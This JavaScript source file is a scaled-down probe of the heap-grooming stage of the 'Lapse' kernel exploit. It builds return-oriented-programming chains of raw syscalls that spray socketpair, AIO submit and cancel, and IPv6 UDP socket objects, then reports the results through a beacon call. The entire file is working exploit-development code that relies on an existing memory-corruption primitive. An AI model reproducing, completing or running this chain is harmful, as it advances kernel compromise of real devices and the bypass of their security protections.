// probe185 — Lapse Stage 0 groom, scaled down (multi-call raw chain test).
//
// Mirrors Lapse's setup():
//   round 0: socketpair(AF_UNIX, SOCK_STREAM, 0, sv)
//   round 1: block 2 AIO workers on sv[0], spray N single-mode AIO reads
//            (fd=-1, 3 sub-reqs), then aio_multi_cancel them
//   round 2: M x socket(AF_INET6, SOCK_DGRAM, IPPROTO_UDP)
//
// N=16, M=8 here; Lapse uses N=0x200, M=64+48.  Expected:
//   POC_OUT sv     = two fds
//   POC_OUT ids    = N nonzero AIO ids (increasing slots)
//   POC_OUT block  = block AIO id
//   POC_OUT cancel = first cancel error (0 or EBUSY)
//   POC_OUT sds    = M socket fds
const p185_SYS_SOCKETPAIR = 0x87;
const p185_SYS_SOCKET = 0x61;
const p185_SYS_AIO_SUBMIT = 0x29d;
const p185_SYS_AIO_CANCEL = 0x29a;
const p185_AF_UNIX = 1;
const p185_SOCK_STREAM = 1;
const p185_AF_INET6 = 28;
const p185_SOCK_DGRAM = 2;
const p185_IPPROTO_UDP = 17;
const p185_AIO_READ = 1;
const p185_N = 16;
const p185_M = 8;

globalThis.POC_ROUNDS = 3;
globalThis.POC_QUIET = true;

let p185_sv = 0;
let p185_block_reqs = 0;
let p185_block_id = 0;
let p185_groom_reqs = 0;
let p185_ids = 0;
let p185_errors = 0;
let p185_sds = 0;

function p185_u32(addr) {
  return stage_view.getUint32(addr - native_context.stage.backing, true);
}

function p185_raw_call(T, rax, args, tag) {
  const regs = [T.pop_rdi, T.pop_rsi, T.pop_rdx, T.pop_rcx, T.pop_r8, T.pop_r9];
  const raw = [T.pop_rax, rax];
  for (let i = 0; i < args.length; i++) {
    raw.push(regs[i], args[i]);
  }
  raw.push(T.syscall_wrapper);
  return { raw, tag };
}

function poc_prepare() {
  p185_sv = malloc(8);
  p185_block_reqs = malloc(0x28 * 2);
  p185_block_id = malloc(4);
  p185_groom_reqs = malloc(0x28 * 3);
  p185_ids = malloc(4 * p185_N);
  p185_errors = malloc(4 * 0x80);
  p185_sds = malloc(8 * p185_M);

  write64(p185_sv, 0);
  write32(p185_block_id, 0);
  for (let i = 0; i < p185_N; i++) write32(p185_ids + i * 4, 0);
  for (let i = 0; i < 0x80; i++) write32(p185_errors + i * 4, 0);
  for (let i = 0; i < p185_M; i++) write64(p185_sds + i * 8, 0);

  // block reqs: nbytes=1, fd filled from sv[0] after round 0
  for (let i = 0; i < 2; i++) {
    write64(p185_block_reqs + i * 0x28 + 0x08, 1);
    write32(p185_block_reqs + i * 0x28 + 0x20, 0);
  }
  // groom reqs: fd=-1 (immediate EBADF completion)
  for (let i = 0; i < 3; i++) write32(p185_groom_reqs + i * 0x28 + 0x20, 0xffffffff);

  globalThis.PROBE_OUTPUTS = [
    { addr: p185_sv, length: 8, tag: 'sv' },
    { addr: p185_block_id, length: 4, tag: 'block' },
    { addr: p185_ids, length: 4 * p185_N, tag: 'ids' },
    { addr: p185_errors, length: 4, tag: 'cancel' },
    { addr: p185_sds, length: 8 * p185_M, tag: 'sds' },
  ];
}

function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;

  if (round === 0) {
    return [p185_raw_call(T, p185_SYS_SOCKETPAIR, [p185_AF_UNIX, p185_SOCK_STREAM, 0, p185_sv], 'socketpair')];
  }

  if (round === 1) {
    const base = native_context.stage.backing;
    const fd0 = stage_view.getUint32(p185_sv - base, true);
    write32(p185_block_reqs + 0x20, fd0);
    write32(p185_block_reqs + 0x28 + 0x20, fd0);

    const plan = [p185_raw_call(T, p185_SYS_AIO_SUBMIT, [p185_AIO_READ, p185_block_reqs, 2, 3, p185_block_id], 'block')];
    for (let i = 0; i < p185_N; i++) {
      plan.push(p185_raw_call(T, p185_SYS_AIO_SUBMIT, [p185_AIO_READ, p185_groom_reqs, 3, 3, p185_ids + i * 4], 'groom' + i));
    }
    plan.push(p185_raw_call(T, p185_SYS_AIO_CANCEL, [p185_ids, p185_N, p185_errors], 'cancel'));
    return plan;
  }

  const plan = [];
  for (let i = 0; i < p185_M; i++) {
    plan.push(p185_raw_call(T, p185_SYS_SOCKET, [p185_AF_INET6, p185_SOCK_DGRAM, p185_IPPROTO_UDP], 'sd' + i));
    // store the fd
    plan[plan.length - 1].raw.push(T.pop_rdi, p185_sds + i * 8, T.store_rax);
  }
  return plan;
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= 3;
}

function poc_finish() {
  const block = p185_u32(p185_block_id);
  const cancel = p185_u32(p185_errors);
  let ids = '';
  for (let i = 0; i < p185_N; i++) ids += p185_u32(p185_ids + i * 4).toString(16) + ',';
  let sds = '';
  for (let i = 0; i < p185_M; i++) sds += p185_u32(p185_sds + i * 8).toString(16) + ',';
  beacon('P185', `block=${block.toString(16)}|cancel=${cancel.toString(16)}|ids=${ids}|sds=${sds}`);
}
